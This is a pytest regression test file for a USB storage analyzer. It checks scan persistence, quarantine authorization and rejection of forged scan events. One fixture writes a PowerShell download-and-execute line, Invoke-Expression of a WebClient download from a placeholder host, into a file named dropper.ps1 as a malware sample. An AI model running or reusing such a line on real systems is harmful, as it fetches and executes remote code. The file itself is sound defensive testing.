"""Regression tests for AUD-SEC-001: detached monitor scan persistence vs A10-02 forged events."""

from __future__ import annotations

import hashlib
import sqlite3
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from usb_analyzer.api import main as api_main
from usb_analyzer.api.security import load_api_token
from usb_analyzer.core.database import EventStore
from usb_analyzer.core.events import DeviceEvent
from usb_analyzer.storage_scanner.scanner import FileFinding, ScanResult
from usb_analyzer.storage_scanner.service import StorageScanService

DEVICE = r"USBSTOR\DISK&VEN_TEST&PROD_MONITOR\MON_PERSIST_01"


def _headers() -> dict[str, str]:
    return {"X-API-Token": load_api_token(api_main.settings)}


class _HttpEventSink:
    """Simulate detached monitor HTTP telemetry publishing via POST /api/v1/events."""

    def __init__(self, client: TestClient, headers: dict[str, str]) -> None:
        self._client = client
        self._headers = headers

    def add(self, event: DeviceEvent) -> DeviceEvent:
        resp = self._client.post(
            "/api/v1/events",
            json=event.model_dump(mode="json"),
            headers=self._headers,
        )
        assert resp.status_code == 201, resp.text
        return DeviceEvent.model_validate(resp.json())


def test_detached_monitor_scan_persists_and_authorizes_c5_quarantine_after_unmount(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    usb_root = tmp_path / "usb_drive"
    usb_root.mkdir()
    payload = usb_root / "dropper.ps1"
    payload_bytes = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://invalid.local/p')"
    payload.write_bytes(payload_bytes)
    expected_sha256 = hashlib.sha256(payload_bytes).hexdigest()

    # Simulate an unmounted/blocked port so C5 authorization must come from recorded scan rows.
    monkeypatch.setattr(api_main, "get_mounted_usb_volumes", lambda _runtime=None: [])

    with TestClient(api_main.app) as client:
        headers = _headers()
        scan_store = EventStore(api_main.settings.database_path)
        sink = _HttpEventSink(client, headers)

        with StorageScanService(sink, scan_store=scan_store, max_workers=1) as service:
            service.schedule(DEVICE, str(usb_root))

        scans = scan_store.list_file_scans(device_id=DEVICE)
        analyses = scan_store.list_file_analyses(device_id=DEVICE)
        assert len(scans) == 1
        assert len(analyses) == 1
        assert analyses[0]["path"] == "dropper.ps1"
        assert analyses[0]["sha256"] == expected_sha256

        storage_resp = client.get(
            "/api/v1/storage/results",
            params={"device_id": DEVICE},
            headers=headers,
        )
        assert storage_resp.status_code == 200, storage_resp.text
        storage_body = storage_resp.json()
        assert len(storage_body["scans"]) == 1
        assert len(storage_body["file_analyses"]) == 1
        assert storage_body["file_analyses"][0]["path"] == "dropper.ps1"
        assert storage_body["file_analyses"][0]["sha256"] == expected_sha256

        quar_resp = client.post(
            "/api/v1/quarantine",
            json={
                "device_id": DEVICE,
                "source_path": str(payload),
                "reason": "C5 recorded scan authorization after port block",
            },
            headers=headers,
        )
        assert quar_resp.status_code == 201, quar_resp.text
        assert quar_resp.json()["authorization"] == "recorded_scan"
        assert not payload.exists()


def test_forged_scan_completed_event_does_not_persist_or_authorize_quarantine(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(api_main, "get_mounted_usb_volumes", lambda _runtime=None: [])

    victim_dir = tmp_path / "host_docs"
    victim_dir.mkdir()
    victim = victim_dir / "secrets.txt"
    victim.write_bytes(b"sensitive local document")
    victim_sha256 = hashlib.sha256(victim.read_bytes()).hexdigest()

    with TestClient(api_main.app) as client:
        headers = _headers()

        forged = {
            "device_id": DEVICE,
            "source": "attacker",
            "severity": "warning",
            "event_type": "scan.completed",
            "details": {
                "scan_id": "forged-scan-001",
                "volume_path": str(victim_dir),
                "files_scanned": 1,
                "flagged_count": 1,
                "max_risk_score": 95,
                "file_analyses": [
                    {
                        "id": "forged-file-001",
                        "scan_id": "forged-scan-001",
                        "device_id": DEVICE,
                        "path": victim.name,
                        "sha256": victim_sha256,
                        "risk_score": 95,
                    }
                ],
            },
        }
        post_resp = client.post("/api/v1/events", json=forged, headers=headers)
        assert post_resp.status_code == 201, post_resp.text

        store = EventStore(api_main.settings.database_path)
        assert store.list_file_scans() == []
        assert store.list_file_analyses() == []

        storage_resp = client.get("/api/v1/storage/results", headers=headers)
        assert storage_resp.status_code == 200, storage_resp.text
        assert storage_resp.json()["scans"] == []
        assert storage_resp.json()["file_analyses"] == []

        quar_resp = client.post(
            "/api/v1/quarantine",
            json={"device_id": DEVICE, "source_path": str(victim), "reason": "forged"},
            headers=headers,
        )
        assert quar_resp.status_code == 403 and "recorded scan" in quar_resp.text, quar_resp.text
        assert victim.is_file()


def test_scan_store_persists_before_terminal_event_publication(tmp_path: Path) -> None:
    scan_store = EventStore(tmp_path / "ordered.db")
    observed_scans_on_publish: list[int] = []
    observed_analyses_on_publish: list[int] = []

    class InspectingSink:
        def add(self, event: DeviceEvent) -> DeviceEvent:
            if event.event_type == "scan.completed":
                observed_scans_on_publish.append(len(scan_store.list_file_scans(device_id=DEVICE)))
                observed_analyses_on_publish.append(len(scan_store.list_file_analyses(device_id=DEVICE)))
            return event

    result = ScanResult(
        root=str(tmp_path),
        files=[
            FileFinding(
                path="payload.ps1",
                size=42,
                sha256="a" * 64,
                risk_score=80,
                classification="high_suspicious",
            )
        ],
    )
    with StorageScanService(InspectingSink(), scanner=lambda _root: result, scan_store=scan_store) as service:
        service.schedule(DEVICE, str(tmp_path))

    assert observed_scans_on_publish == [1]
    assert observed_analyses_on_publish == [1]


def test_scan_store_sqlite_error_is_recorded_without_dropping_terminal_event(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    scan_store = EventStore(tmp_path / "failing.db")

    def _boom(**_kwargs: object) -> None:
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr(scan_store, "save_scan_results", _boom)

    published: list[DeviceEvent] = []

    class RecordingSink:
        def add(self, event: DeviceEvent) -> DeviceEvent:
            published.append(event)
            return event

    result = ScanResult(root=str(tmp_path))
    with StorageScanService(RecordingSink(), scanner=lambda _root: result, scan_store=scan_store) as service:
        service.schedule(DEVICE, str(tmp_path))

    completed = next(e for e in published if e.event_type == "scan.completed")
    assert "OperationalError: database is locked" in completed.details.get("scan_persistence_error", "")
